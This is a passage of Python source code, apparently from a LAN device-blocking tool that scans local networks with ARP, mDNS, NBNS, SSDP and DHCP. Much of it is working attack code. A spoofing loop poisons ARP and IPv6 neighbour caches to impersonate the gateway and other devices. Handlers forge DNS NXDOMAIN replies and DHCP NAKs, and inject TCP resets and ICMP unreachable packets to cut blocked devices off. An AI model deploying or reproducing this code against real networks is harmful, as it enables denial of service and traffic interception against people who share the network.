                if rtype in (1, 28):
                    addr = self._dns_ip_address(rdata)
                    if addr and name_from_rr:
                        self._remember_name(name_from_rr, ip=addr, mac=src_mac, priority=4)
                        self._remember_name(name_from_rr, ip=src_ip, mac=src_mac, priority=4)
                elif rtype in (5, 12, 33):
                    target = " ".join(self._text_values(rdata)).strip()
                    if rtype == 33 and target:
                        parts = target.split()
                        target = parts[-1] if parts else ""
                    target_name = self._clean_hostname(target)
                    if target_name and src_ip:
                        self._remember_name(target_name, ip=src_ip, mac=src_mac, priority=3)
                    if name_from_rr and src_ip:
                        self._remember_name(name_from_rr, ip=src_ip, mac=src_mac, priority=4)
                elif rtype == 16:
                    friendly_keys = (
                        "fn", "friendlyname", "friendly_name", "device_name",
                        "devicename", "name",
                    )
                    host_keys = ("hostname", "host", "hn", "mdns_hostname")
                    for key, value in self._dns_txt_values(rdata):
                        if not value:
                            continue
                        if key in friendly_keys and src_ip:
                            self._remember_name(value, ip=src_ip, mac=src_mac, priority=8)
                        elif key in host_keys and src_ip:
                            self._remember_name(value, ip=src_ip, mac=src_mac, priority=5)
        except Exception:
            pass

    def _extract_dhcp_name(self, pkt):
        if not pkt.haslayer(DHCP):
            return None
        for opt in pkt[DHCP].options:
            if not (isinstance(opt, tuple) and len(opt) >= 2):
                continue
            key = str(opt[0]).lower()
            if key in ("hostname", "client_fqdn"):
                candidate = self._clean_hostname(opt[1])
                if candidate:
                    return candidate
        return None

    def _send_mdns_queries(self, ips=None, force=False):
        now = time.time()
        with self.lock:
            if not force and now - self._mdns_last_query < 1.5:
                return
            self._mdns_last_query = now
        qnames = [
            "_services._dns-sd._udp.local",
            "_device-info._tcp.local",
            "_workstation._tcp.local",
            "_airplay._tcp.local",
            "_raop._tcp.local",
            "_googlecast._tcp.local",
            "_companion-link._tcp.local",
            "_homekit._tcp.local",
            "_ipp._tcp.local",
            "_printer._tcp.local",
            "_smb._tcp.local",
        ]
        for ip in ips or []:
            try:
                if ipaddress.ip_address(ip).version == 4:
                    rev = ".".join(reversed(str(ip).split("."))) + ".in-addr.arpa"
                    qnames.append(rev)
            except ValueError:
                continue
        for qname in qnames:
            try:
                pkt = Ether(dst="01:00:5e:00:00:fb", src=self.real_mac)/\
                      IP(dst="224.0.0.251", ttl=255)/\
                      UDP(sport=5353, dport=5353)/\
                      DNS(id=0, qr=0, qd=DNSQR(qname=qname, qtype="PTR"))
                sendp(pkt, verbose=False, iface=self.interface)
            except Exception:
                pass
        if self.local_ipv6_ll:
            for qname in qnames[:11]:
                try:
                    pkt = Ether(dst="33:33:00:00:00:fb", src=self.real_mac)/\
                          IPv6(src=self.local_ipv6_ll, dst="ff02::fb", hlim=255)/\
                          UDP(sport=5353, dport=5353)/\
                          DNS(id=0, qr=0, qd=DNSQR(qname=qname, qtype="PTR"))
                    sendp(pkt, verbose=False, iface=self.interface)
                except Exception:
                    pass

    @staticmethod
    def _build_nbns_query(txid=None, broadcast=False):
        txid = txid or random.randint(1, 65535)
        pkt = NBNSHeader(
            NAME_TRN_ID=txid, NM_FLAGS=1 if broadcast else 0, QDCOUNT=1
        ) / NBNSNodeStatusRequest()
        return txid, bytes(pkt)

    def _parse_nbns_packet(self, data, expected_txid=None):
        if not data:
            return None
        try:
            resp = NBNSHeader(data)
            if expected_txid is not None and getattr(resp, "NAME_TRN_ID", None) != expected_txid:
                return None
            node = resp.getlayer(NBNSNodeStatusResponse)
            if node is None and len(data) > 12:
                try:
                    node = NBNSNodeStatusResponse(data[12:])
                except Exception:
                    node = None
            if node is not None:
                name = self._nbns_node_name(node)
                if name:
                    return name
            qr = resp.getlayer(NBNSQueryResponse)
            if qr is not None:
                return self._clean_hostname(getattr(qr, "RR_NAME", None))
        except Exception:
            pass
        return None

    def _nbns_lookup(self, ip, mac=None, timeout=0.55):
        txid, payload = self._build_nbns_query()
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
        try:
            sock.settimeout(timeout)
            for bind_addr in ((self.local_ip, 137), (self.local_ip, 0)):
                try:
                    sock.bind(bind_addr)
                    break
                except OSError:
                    continue
            sock.connect((ip, 137))
            sock.send(payload)
            data, _ = sock.recvfrom(2048)
            return self._parse_nbns_packet(data, txid)
        except Exception:
            return None
        finally:
            try:
                sock.close()
            except OSError:
                pass

    def _nbns_resolve_many(self, entries, timeout=0.6):
        targets = []
        for entry in entries or []:
            ip = entry.get("ip")
            mac_l = entry.get("mac_l") or str(entry.get("mac", "")).lower()
            if not ip or not mac_l or entry.get("saved_name"):
                continue
            with self.lock:
                existing_pri = max(
                    self._name_priority_ip.get(str(ip), 0),
                    self._name_priority_mac.get(mac_l, 0),
                )
            if existing_pri >= 6:
                continue
            targets.append({"ip": ip, "mac_l": mac_l})
        if not targets:
            return
        pending = {}
        payloads = []
        for entry in targets:
            txid, payload = self._build_nbns_query()
            while txid in pending:
                txid, payload = self._build_nbns_query()
            pending[txid] = entry
            payloads.append((entry["ip"], payload))
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
        try:
            for bind_addr in ((self.local_ip, 137), (self.local_ip, 0)):
                try:
                    sock.bind(bind_addr)
                    break
                except OSError:
                    continue
            for ip, payload in payloads:
                try:
                    sock.sendto(payload, (ip, 137))
                except OSError:
                    pass
            deadline = time.time() + timeout
            while pending and time.time() < deadline:
                sock.settimeout(max(0.03, deadline - time.time()))
                try:
                    data, addr = sock.recvfrom(2048)
                except socket.timeout:
                    break
                except OSError:
                    break
                try:
                    txid = NBNSHeader(data).NAME_TRN_ID
                except Exception:
                    continue
                entry = pending.get(txid)
                if entry is None:
                    continue
                name = self._parse_nbns_packet(data, txid)
                if not name:
                    continue
                pending.pop(txid, None)
                self._link_cached_name(entry["ip"], entry["mac_l"])
                self._remember_name(
                    name, ip=entry["ip"], mac=entry["mac_l"], priority=6
                )
        except Exception:
            pass
        finally:
            try:
                sock.close()
            except OSError:
                pass

    def _nbns_broadcast(self, timeout=0.6):
        now = time.time()
        with self.lock:
            if now - self._nbns_last_broadcast < 2:
                return
            self._nbns_last_broadcast = now
        try:
            net = ipaddress.ip_network(self._subnet_str, strict=False)
            broadcast = str(net.broadcast_address)
        except Exception:
            return
        txid, payload = self._build_nbns_query(broadcast=True)
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
            sock.bind((self.local_ip, 0))
            sock.sendto(payload, (broadcast, 137))
            deadline = time.time() + timeout
            while time.time() < deadline:
                sock.settimeout(max(0.05, min(0.15, deadline - time.time())))
                try:
                    data, addr = sock.recvfrom(2048)
                except socket.timeout:
                    continue
                except OSError:
                    break
                name = self._parse_nbns_packet(data, txid)
                if name and addr[0] != self.local_ip:
                    self._remember_name(
                        name, ip=addr[0], mac=self._get_target_mac(addr[0]), priority=6
                    )
        except Exception:
            pass
        finally:
            try:
                sock.close()
            except OSError:
                pass

    @staticmethod
    def _parse_ssdp_headers(data):
        try:
            text = data.decode("iso-8859-1", errors="ignore") if isinstance(data, bytes) else str(data)
        except Exception:
            return {}
        headers = {}
        for line in text.splitlines()[1:]:
            if ":" not in line:
                continue
            key, value = line.split(":", 1)
            headers[key.strip().lower()] = value.strip()
        return headers

    def _parse_upnp_description(self, data):
        values = {}
        try:
            if isinstance(data, bytes):
                if len(data) > 131072:
                    return values
                root = ET.fromstring(data)
            else:
                root = ET.fromstring(str(data).encode("utf-8"))
        except Exception:
            return values
        for elem in root.iter():
            try:
                tag = elem.tag.rsplit("}", 1)[-1].lower()
            except Exception:
                continue
            if tag in ("friendlyname", "modelname", "manufacturer"):
                text = (elem.text or "").strip()
                if text and tag not in values:
                    values[tag] = text
        return values

    def _fetch_upnp_name(self, location, source_ip):
        try:
            parts = urlsplit(location)
            if parts.scheme.lower() != "http" or not parts.hostname:
                return None
            host = parts.hostname
            try:
                ipaddress.ip_address(host)
                target_ip = host
            except ValueError:
                if not host.lower().endswith((".local", ".lan", ".home", ".localdomain")):
                    return None
                target_ip = socket.gethostbyname(host)
            if ipaddress.ip_address(target_ip).version != 4:
                return None
            if not (target_ip == source_ip or self._is_local_ip(target_ip)):
                return None
            port = parts.port or 80
            path = parts.path or "/"
            if parts.query:
                path += "?" + parts.query
            conn = http.client.HTTPConnection(target_ip, port, timeout=0.6)
            try:
                conn.request("GET", path, headers={
                    "Host": parts.netloc,
                    "User-Agent": "Advanced-ARP-Controller/2.0",
                    "Connection": "close",
                })
                resp = conn.getresponse()
                if resp.status != 200:
                    return None
                data = resp.read(65536)
            finally:
                conn.close()
            info = self._parse_upnp_description(data)
            return (
                self._clean_hostname(info.get("friendlyname"))
                or self._clean_hostname(info.get("modelname"))
            )
        except Exception:
            return None

    def _ssdp_discover(self, timeout=1.0):
        now = time.time()
        with self.lock:
            if now - self._ssdp_last_query < 8:
                return
            self._ssdp_last_query = now
        if not self.local_ip or not self.real_mac:
            return
        message = (
            "M-SEARCH * HTTP/1.1\r\n"
            "HOST: 239.255.255.250:1900\r\n"
            'MAN: "ssdp:discover"\r\n'
            "MX: 1\r\n"
            "ST: ssdp:all\r\n\r\n"
        ).encode("ascii")
        locations = {}
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(self.local_ip))
            except OSError:
                pass
            try:
                sock.bind((self.local_ip, 0))
            except OSError:
                pass
            sock.sendto(message, ("239.255.255.250", 1900))
            deadline = time.time() + timeout
            while time.time() < deadline:
                sock.settimeout(max(0.05, min(0.2, deadline - time.time())))
                try:
                    data, addr = sock.recvfrom(4096)
                except socket.timeout:
                    continue
                except OSError:
                    break
                headers = self._parse_ssdp_headers(data)
                location = headers.get("location")
                if not location:
                    continue
                if addr[0] != self.local_ip and not self._is_local_ip(addr[0]):
                    continue
                locations.setdefault(location, addr[0])
        except Exception:
            pass
        finally:
            try:
                sock.close()
            except OSError:
                pass
        if not locations:
            return

        def fetch(location, source_ip):
            cached = self._ssdp_cache.get(location)
            if cached and now - cached[1] < 300:
                return cached[0]
            name = self._fetch_upnp_name(location, source_ip)
            if name:
                self._ssdp_cache[location] = (name, now)
            return name

        names = {}
        try:
            with ThreadPoolExecutor(max_workers=min(4, len(locations))) as executor:
                futures = {
                    executor.submit(fetch, location, source_ip): location
                    for location, source_ip in locations.items()
                }
                for future, location in futures.items():
                    try:
                        names[location] = future.result(timeout=1.0)
                    except Exception:
                        pass
        except Exception:
            pass
        for location, source_ip in locations.items():
            name = names.get(location)
            if name:
                self._remember_name(
                    name, ip=source_ip,
                    mac=self._get_target_mac(source_ip), priority=8,
                )

    def _get_hostname(self, ip, mac=None, use_nbns=True):
        """Multi-protocol hostname discovery (passive cache, DNS, NBNS)."""
        cached = self._lookup_cached_name(ip=ip, mac=mac)
        if cached:
            return cached
        try:
            name = self._clean_hostname(socket.gethostbyaddr(ip)[0])
            if name:
                self._remember_name(name, ip=ip, mac=mac, priority=3)
                return name
        except Exception:
            pass
        if use_nbns:
            name = self._nbns_lookup(ip, mac)
            if name:
                self._remember_name(name, ip=ip, mac=mac, priority=6)
                return name
        return None

    def _resolve_hostname_entries(self, entries, timeout=1.1):
        jobs = [
            e for e in entries
            if not e.get("saved_name")
            and not self._lookup_cached_name(ip=e.get("ip"), mac=e.get("mac"))
        ]
        if not jobs:
            return
        executor = ThreadPoolExecutor(
            max_workers=min(8, len(jobs)), thread_name_prefix="arp-name"
        )
        try:
            futures = {
                executor.submit(self._get_hostname, e["ip"], e["mac"], False): e
                for e in jobs
            }
            done, pending = wait(list(futures), timeout=timeout)
            for future in done:
                try:
                    future.result()
                except Exception:
                    pass
            for future in pending:
                future.cancel()
        finally:
            executor.shutdown(wait=False)

    def scan(self):
        if not self.gateway_ip:
            return []
        ip_range = self._subnet_str or (".".join(self.gateway_ip.split(".")[:-1]) + ".0/24")
        ssdp_thread = threading.Thread(target=self._ssdp_discover, daemon=True)
        ssdp_thread.start()
        threading.Thread(target=self._nbns_broadcast, daemon=True).start()
        self._send_mdns_queries()

        try:
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_range),
                timeout=2, retry=1, verbose=False, iface=self.interface
            )
        except Exception:
            ans = []

        db = load_db().get("devices", {})
        entries = []
        seen = set()
        new_macs = []
        for _, rec in ans:
            ip = rec.psrc
            mac = rec.hwsrc
            if ip == self.gateway_ip or ip in seen:
                continue
            seen.add(ip)
            mac_l = mac.lower()
            with self.lock:
                self.known_macs[ip] = mac
                old_ip = self._seen_snapshot.get(mac_l)
                if old_ip and old_ip != ip:
                    self._add_event(
                        "ip_change", f"{mac} changed IP {old_ip} -> {ip}",
                        ip=ip, mac=mac_l,
                    )
                elif not old_ip:
                    new_macs.append((ip, mac_l))
                self._seen_snapshot[mac_l] = ip
            self._link_cached_name(ip, mac_l)
            saved_info = (
                db.get(mac) or db.get(mac.upper()) or db.get(mac_l) or {}
            )
            entries.append({
                "ip": ip, "mac": mac, "mac_l": mac_l,
                "saved_info": saved_info,
                "saved_name": bool(saved_info.get("name")),
            })

        if entries:
            self._send_mdns_queries(ips=[e["ip"] for e in entries], force=True)
            nbns_thread = threading.Thread(
                target=self._nbns_resolve_many, args=(entries,), daemon=True
            )
            nbns_thread.start()
            self._resolve_hostname_entries(entries, timeout=1.0)
            nbns_thread.join(timeout=0.15)
            ssdp_thread.join(timeout=0.2)
            for e in entries:
                self._link_cached_name(e["ip"], e["mac_l"])

        devices = []
        for entry in entries:
            ip = entry["ip"]
            mac = entry["mac"]
            mac_l = entry["mac_l"]
            saved_info = entry["saved_info"]

            # Lookup Vendor
            oui = mac.upper()[:8]
            vendor = VENDORS.get(oui, "Unknown Vendor")

            # If still unknown, check for Randomized MAC pattern
            randomized = False
            if vendor == "Unknown Vendor" and oui[1] in '26AE':
                vendor = "Randomized (Private) MAC"
                randomized = True
            elif vendor == "Unknown Vendor":
                for prefix, name in VENDORS.items():
                    if oui.startswith(prefix):
                        vendor = name
                        break

            # Persistent Data
            discovered_name = self._lookup_cached_name(ip=ip, mac=mac_l)
            name = saved_info.get("name") or discovered_name or "Unknown Device"
            icon = saved_info.get("icon") or self._detect_icon(vendor, name)

            with self.lock:
                info = self.active_targets.get(ip)
                blocked_by_list = mac_l in self.blocklist
                default_profile = self.block_profile
                default_ports = list(self.block_ports)
                default_allow_ports = list(self.block_allow_ports)
                default_allow_ips = list(self.block_allow_ips)
            if (blocked_by_list and (not info or not info.get("running")
                                     or str(info.get("mac", "")).lower() != mac_l)):
                self._ensure_attack(
                    ip, mac, self.block_mode, default_profile,
                    default_ports, default_allow_ports, default_allow_ips,
                )
            is_attacking = self._is_attacking_device(ip)
            with self.lock:
                info = self.active_targets.get(ip)
                dev_mode = info.get("mode", self.block_mode) if info else self.block_mode
                dev_profile = info.get("profile", self.block_profile) if info else self.block_profile
                ipv6 = list(self.ipv6_by_mac.get(mac_l, []))

            devices.append({
                "ip": ip, "mac": mac, "vendor": vendor,
                "name": name, "icon": icon,
                "custom_name": bool(saved_info.get("name")),
                "attacking": is_attacking,
                "mode": dev_mode,
                "profile": dev_profile,
                "randomized": randomized,
                "ipv6": ipv6,
                "bandwidth": self.get_bandwidth(ip)
            })
        for ip, mac_l in new_macs:
            label = self._lookup_cached_name(ip=ip, mac=mac_l) or ip
            self._add_event(
                "new_device", f"New device {label} ({ip}, {mac_l})",
                ip=ip, mac=mac_l,
            )
        if devices:
            self._reconcile_targets(devices)
        return devices

    def _spoof_loop(self, ip, mac, mode="both"):
        real_mac = self.real_mac
        use_v4 = self._mode_allows(mode, "ipv4")
        use_v6 = self._mode_allows(mode, "ipv6")
        current_thread = threading.current_thread()
        iteration = 0
        peers = []
        while True:
            with self.lock:
                info = self.active_targets.get(ip)
                if not info or not info.get("running"):
                    break
                if info.get("thread") is not current_thread:
                    break
                if str(info.get("mac", "")).lower() != mac.lower():
                    break
                if info.get("mode", "both") != mode:
                    break
                if use_v4 and iteration % 5 == 0:
                    peers = [
                        (pip, pmac) for pip, pmac in self.known_macs.items()
                        if pip not in (ip, self.gateway_ip, self.local_ip)
                        and pmac and pmac.lower() != mac.lower()
                    ]
            iteration += 1
            try:
                v4_packets, v6_packets = self._get_or_build_poison(ip, mac, mode)
                burst = 3 if iteration % 7 == 0 else 2
                if use_v4:
                    for pkt in v4_packets:
                        sendp(pkt, count=burst, inter=0.004, verbose=False)
                if use_v6:
                    for pkt in v6_packets:
                        sendp(pkt, count=2, inter=0.004, verbose=False)
                if use_v4 and iteration % 4 == 1:
                    for pip, pmac in peers:
                        try:
                            sendp(Ether(dst=mac, src=real_mac)/ARP(
                                op=2, pdst=ip, hwdst=mac, psrc=pip, hwsrc=real_mac
                            ), count=2, inter=0.003, verbose=False)
                            sendp(Ether(dst=pmac, src=real_mac)/ARP(
                                op=2, pdst=pip, hwdst=pmac, psrc=ip, hwsrc=real_mac
                            ), count=2, inter=0.003, verbose=False)
                        except Exception:
                            pass
                time.sleep(random.uniform(0.22, 0.38))
            except Exception:
                time.sleep(0.1)

    def _handle_dns(self, pkt):
        """Return NXDOMAIN for DNS queries from blocked devices."""
        try:
            if not pkt.haslayer(DNS) or not pkt.haslayer(IP) or pkt[DNS].qr != 0:
                return
            target_ip = pkt[IP].src
            if not self._is_blocked_ip(target_ip):
                return
            target_mac = self._get_target_mac(target_ip) or pkt[Ether].src
            resp = Ether(dst=target_mac, src=self.real_mac)/\
                   IP(src=pkt[IP].dst, dst=target_ip)/\
                   UDP(dport=pkt[UDP].sport, sport=53)/\
                   DNS(id=pkt[DNS].id, qr=1, aa=1, rcode=3, qd=pkt[DNS].qd)
            sendp(resp, count=2, verbose=False)
        except Exception:
            pass

    def _handle_dhcp(self, pkt):
        """Blocks blocked devices from obtaining IP addresses via DHCP NAK."""
        try:
            if not pkt.haslayer(DHCP) or not pkt.haslayer(BOOTP):
                return
            msg_type = None
            for opt in pkt[DHCP].options:
                if isinstance(opt, tuple) and len(opt) >= 2 and opt[0] == "message-type":
                    msg_type = opt[1]
                    break
            if msg_type not in [1, 3]:
                return
            target_mac = pkt[Ether].src
            if not self._is_blocked_mac(target_mac):
                return
            nak = Ether(dst=target_mac, src=self.real_mac)/\
                  IP(src=self.gateway_ip, dst="255.255.255.255")/\
                  UDP(sport=67, dport=68)/\
                  BOOTP(op=2, xid=pkt[BOOTP].xid, yiaddr="0.0.0.0",
                        siaddr="0.0.0.0", chaddr=pkt[BOOTP].chaddr)/\
                  DHCP(options=[("message-type", "nak"),
                                ("server_id", self.gateway_ip), "end"])
            sendp(nak, count=2, verbose=False)
        except Exception:
            pass

    def _handle_arp_ndp(self, pkt):
        """Answer ARP/NDP requests and react to legitimate cache refreshes."""
        try:
            if pkt.haslayer(ARP):
                arp = pkt[ARP]
                if arp.op == 1:
                    requester_ip = arp.psrc
                    requester_mac = pkt[Ether].src if pkt.haslayer(Ether) else arp.hwsrc
                    if arp.pdst == self.gateway_ip and self._is_blocked_ip(requester_ip):
                        reply = Ether(dst=requester_mac, src=self.real_mac)/ARP(
                            op=2, psrc=self.gateway_ip, hwsrc=self.real_mac,
                            pdst=requester_ip, hwdst=requester_mac
                        )
                        sendp(reply, verbose=False)
                        self._force_repoison(requester_ip)
                    elif self._is_blocked_ip(arp.pdst):
                        reply = Ether(dst=requester_mac, src=self.real_mac)/ARP(
                            op=2, psrc=arp.pdst, hwsrc=self.real_mac,
                            pdst=requester_ip, hwdst=requester_mac
                        )
                        sendp(reply, verbose=False)
                        self._force_repoison(requester_ip)
                elif arp.op == 2:
                    if self._is_blocked_ip(arp.psrc):
                        self._force_repoison(arp.psrc)
                    if self._is_blocked_ip(arp.pdst):
                        self._force_repoison(arp.pdst)
                    if arp.psrc == self.gateway_ip and self._is_blocked_ip(arp.pdst):
                        self._force_repoison(arp.pdst)
            elif pkt.haslayer(ICMPv6ND_NS) and pkt.haslayer(IPv6) and self.gateway_ipv6:
                ns = pkt[ICMPv6ND_NS]
                requester_mac = pkt[Ether].src
                if ns.tgt == self.gateway_ipv6 and self._is_blocked_mac(requester_mac):
                    na = Ether(dst=requester_mac, src=self.real_mac)/\
                         IPv6(src=self.gateway_ipv6, dst=pkt[IPv6].src)/\
                         ICMPv6ND_NA(tgt=self.gateway_ipv6, R=1, S=1, O=1)/\
                         ICMPv6NDOptDstLLAddr(lladdr=self.real_mac)
                    sendp(na, verbose=False)
                    self._force_repoison_by_mac(requester_mac)
            elif pkt.haslayer(IPv6) and pkt.haslayer(Ether):
                if pkt.haslayer(ICMPv6ND_NA) or pkt.haslayer(ICMPv6ND_RA):
                    src_mac = pkt[Ether].src.lower()
                    if src_mac == (self.gateway_mac or "").lower():
                        self._force_repoison_all()
        except Exception:
            pass

    def _should_send_reset(self, key, interval=0.5):
        now = time.time()
        with self.lock:
            last = self._reset_times.get(key, 0)
            if now - last < interval:
                return False
            self._reset_times[key] = now
            if len(self._reset_times) > 4096:
                cutoff = now - 10
                self._reset_times = {k: v for k, v in self._reset_times.items() if v > cutoff}
        return True

    def _handle_reset4(self, pkt):
        """Tear down active IPv4 TCP/UDP sessions of blocked devices."""
        try:
            if not pkt.haslayer(IP) or not pkt.haslayer(Ether):
                return
            src = pkt[IP].src
            dst = pkt[IP].dst
            target_ip = None
            if self._is_blocked_ip(src):
                target_ip = src
            elif self._is_blocked_ip(dst):
                target_ip = dst
            if not target_ip or self.local_ip in (src, dst):
                return
            mac = self._get_target_mac(target_ip)
            if not mac:
                return

            if pkt.haslayer(TCP):
                t = pkt[TCP]
                flags = int(t.flags)
                if flags & 0x04:
                    return
                if not self._should_send_reset((target_ip, src, dst, t.sport, t.dport), 0.5):
                    return
                if src == target_ip:
                    if flags & 0x02:
                        rst = Ether(dst=mac, src=self.real_mac)/\
                              IP(src=dst, dst=target_ip)/\
                              TCP(sport=t.dport, dport=t.sport, flags="RA",
                                  seq=0, ack=t.seq + 1)
                    else:
                        seq = t.ack if (flags & 0x10) else 0
                        rst = Ether(dst=mac, src=self.real_mac)/\
                              IP(src=dst, dst=target_ip)/\
                              TCP(sport=t.dport, dport=t.sport, flags="R", seq=seq)
                    sendp(rst, verbose=False)
                    if dst != self.gateway_ip:
                        out_mac = self._get_target_mac(dst) or self.gateway_mac
                        if out_mac:
                            hdr_len = (t.dataofs * 4) if t.dataofs else 20
                            payload_len = len(bytes(t.payload))
                            if flags & 0x02:
                                rst2 = Ether(dst=out_mac, src=self.real_mac)/\
                                       IP(src=target_ip, dst=dst)/\
                                       TCP(sport=t.sport, dport=t.dport, flags="RA",
                                           seq=0, ack=t.seq + 1)
                            else:
                                rst2 = Ether(dst=out_mac, src=self.real_mac)/\
                                       IP(src=target_ip, dst=dst)/\
                                       TCP(sport=t.sport, dport=t.dport, flags="R",
                                           seq=t.seq + hdr_len + payload_len)
                            sendp(rst2, verbose=False)
                else:
                    flags = int(t.flags)
                    if flags & 0x02:
                        seq = t.seq + 1
                    else:
                        seq = t.seq + ((t.dataofs * 4) if t.dataofs else 20) + len(bytes(t.payload))
                    rst = Ether(dst=mac, src=self.real_mac)/\
                          IP(src=src, dst=target_ip)/\
                          TCP(sport=t.sport, dport=t.dport, flags="R", seq=seq)
                    sendp(rst, verbose=False)
            elif pkt.haslayer(UDP):
                if src != target_ip:
                    return
                u = pkt[UDP]
                if (u.dport == 53 or u.sport == 53 or
                        u.dport in (67, 68) or u.sport in (67, 68)):
                    return
                if not self._should_send_reset((target_ip, src, dst, u.sport, u.dport), 0.3):
                    return
                quote = bytes(pkt[IP])[:28]
                icmp = Ether(dst=mac, src=self.real_mac)/\
                       IP(src=self.gateway_ip or dst, dst=target_ip)/\
                       ICMP(type=3, code=3)/Raw(load=quote)
                sendp(icmp, verbose=False)
        except Exception:
            pass

    def _handle_reset6(self, pkt):
        """Tear down active IPv6 TCP/UDP sessions of blocked devices."""
        try:
            if not pkt.haslayer(IPv6) or not pkt.haslayer(Ether):
                return
            if not (pkt.haslayer(TCP) or pkt.haslayer(UDP)):
                return
            eth = pkt[Ether]
            src_mac = eth.src.lower()
            dst_mac = eth.dst.lower()
            target_mac = None
            outbound = False
            if self._is_blocked_mac(src_mac, family="ipv6"):
                target_mac = src_mac
                outbound = True
            elif self._is_blocked_mac(dst_mac, family="ipv6"):
                target_mac = dst_mac
            if not target_mac:
                return
            src = pkt[IPv6].src
            dst = pkt[IPv6].dst

            if pkt.haslayer(TCP):
                t = pkt[TCP]
                flags = int(t.flags)
                if flags & 0x04:
                    return
                key = ("6", target_mac, src, dst, t.sport, t.dport)
                if not self._should_send_reset(key, 0.5):
                    return
                if outbound:
                    if flags & 0x02:
                        rst = Ether(dst=target_mac, src=self.real_mac)/\
                              IPv6(src=dst, dst=src)/\
                              TCP(sport=t.dport, dport=t.sport, flags="RA",
                                  seq=0, ack=t.seq + 1)
                    else:
                        seq = t.ack if (flags & 0x10) else 0
                        rst = Ether(dst=target_mac, src=self.real_mac)/\
                              IPv6(src=dst, dst=src)/\
                              TCP(sport=t.dport, dport=t.sport, flags="R", seq=seq)
                else:
                    if flags & 0x02:
                        seq = t.seq + 1
                    else:
                        seq = t.seq + ((t.dataofs * 4) if t.dataofs else 20) + len(bytes(t.payload))
                    rst = Ether(dst=target_mac, src=self.real_mac)/\
                          IPv6(src=src, dst=dst)/\
                          TCP(sport=t.sport, dport=t.dport, flags="R", seq=seq)
                sendp(rst, verbose=False)
            elif pkt.haslayer(UDP):
                if not outbound:
                    return
                u = pkt[UDP]
                key = ("6", target_mac, src, dst, u.sport, u.dport)
                if not self._should_send_reset(key, 0.3):
                    return
                quote = bytes(pkt[IPv6])[:1232]
                icmp = Ether(dst=target_mac, src=self.real_mac)/\
                       IPv6(src=dst, dst=src)/\
                       ICMPv6DestUnreach(code=4)/Raw(load=quote)
                sendp(icmp, verbose=False)
        except Exception:
            pass

    def _add_event(self, event_type, message, ip=None, mac=None):
        with self.lock:
            self._event_seq += 1
            self.events.append({
                "seq": self._event_seq,
                "time": time.time(),
                "type": event_type,
                "message": message,
                "ip": ip,
                "mac": mac,
            })

    def _record_ipv6(self, mac, addr, sync=True):
        if not mac or not addr:
            return
        mac = mac.lower()
        try:
            parsed = ipaddress.ip_address(addr)
        except ValueError:
            return
        if parsed.version != 6 or parsed.is_multicast or parsed.is_unspecified:
            return
        if addr in (self.local_ipv6_ll, self.gateway_ipv6):
            return
        target_ip = None
        with self.lock:
            addrs = self.ipv6_by_mac.setdefault(mac, [])
            if addr in addrs:
                return
            addrs.append(addr)
            self.ipv6_by_mac[mac] = sorted(addrs)
            for ip, info in self.active_targets.items():
                if str(info.get("mac", "")).lower() == mac:
                    target_ip = ip
                    info["ipv6_addrs"] = list(self.ipv6_by_mac[mac])
                    break
        if target_ip:
            self._add_event("ipv6", f"Tracked IPv6 {addr} for {target_ip}", ip=target_ip, mac=mac)
            if sync:
                self._sync_firewall()

    def _handle_discovery(self, pkt):
        seen = set()
        if pkt.haslayer(ARP):
            arp = pkt[ARP]
            if arp.op in (1, 2) and arp.psrc and arp.hwsrc:
                mac = str(arp.hwsrc).lower()
                ip = str(arp.psrc)
                if (mac != "00:00:00:00:00:00" and mac != (self.real_mac or "").lower()
                        and ip not in (self.local_ip, self.gateway_ip)
                        and self._is_local_ip(ip)):
                    seen.add((ip, mac))
        if pkt.haslayer(BOOTP) and pkt.haslayer(Ether):
            try:
                mac = ":".join(f"{b:02x}" for b in bytes(pkt[BOOTP].chaddr)[:6])
                if valid_mac(mac) and mac != "00:00:00:00:00:00":
                    ip = str(pkt[BOOTP].ciaddr or "")
                    if not ip or ip == "0.0.0.0":
                        ip = str(pkt[BOOTP].yiaddr or "")
                    if (not ip or ip == "0.0.0.0") and pkt.haslayer(DHCP):
                        for opt in pkt[DHCP].options:
                            if isinstance(opt, tuple) and len(opt) >= 2 and opt[0] == "requested_addr":
                                ip = str(opt[1])
                                break
                    if ip and ip != "0.0.0.0" and not self._is_local_ip(ip):
                        ip = ""
                    if (mac != (self.real_mac or "").lower()
                            and ip and self._is_local_ip(ip)):
                        seen.add((ip, mac))
                    hostname = self._extract_dhcp_name(pkt)
                    if hostname:
                        self._remember_name(
                            hostname,
                            ip=ip if ip and ip != "0.0.0.0" else None,
                            mac=mac, priority=6,
                        )
            except Exception:
                pass
        if pkt.haslayer(IP):
            try:
                src_ip = pkt[IP].src
                src_mac = pkt[Ether].src.lower() if pkt.haslayer(Ether) else None
                if src_mac == (self.real_mac or "").lower():
                    src_mac = None
                if src_ip and src_ip != self.local_ip:
                    if pkt.haslayer(NBNSNodeStatusResponse):
                        resp = pkt.getlayer(NBNSNodeStatusResponse)
                        name = self._nbns_node_name(resp)
                        if name:
                            self._remember_name(name, ip=src_ip, mac=src_mac, priority=6)
                    if pkt.haslayer(NBNSQueryResponse):
                        resp = pkt.getlayer(NBNSQueryResponse)
                        name = self._clean_hostname(resp.RR_NAME)
                        if name:
                            self._remember_name(name, ip=src_ip, mac=src_mac, priority=6)
                    self._handle_dns_names(pkt, src_ip, src_mac)
            except Exception:
                pass
        if pkt.haslayer(IPv6) and pkt.haslayer(Ether):
            if pkt.haslayer(UDP):
                src_mac = pkt[Ether].src.lower()
                if src_mac != (self.real_mac or "").lower():
                    self._handle_dns_names(pkt, pkt[IPv6].src, src_mac)
            mac = pkt[Ether].src.lower()
            if mac != (self.real_mac or "").lower():
                for addr in (pkt[IPv6].src, pkt[IPv6].dst):
                    if not addr or addr.startswith("ff") or addr == "::":
